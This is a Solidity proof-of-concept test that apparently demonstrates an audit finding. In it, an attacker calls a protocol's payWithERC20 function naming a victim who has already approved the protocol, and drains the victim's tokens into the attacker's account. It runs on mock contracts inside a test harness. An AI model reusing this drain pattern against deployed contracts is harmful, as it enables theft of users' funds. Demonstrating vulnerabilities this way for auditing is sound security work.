// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_580_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        uint256 cost = 100e18;

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), cost);

        mockToken.mint(victim, cost);
        vm.prank(victim);
        mockToken.approve(address(blueprint), cost);

        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), cost, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), cost, "attacker did not receive drained tokens");
        assertEq(mockToken.balanceOf(victim), 0, "victim balance not drained");
    }
}
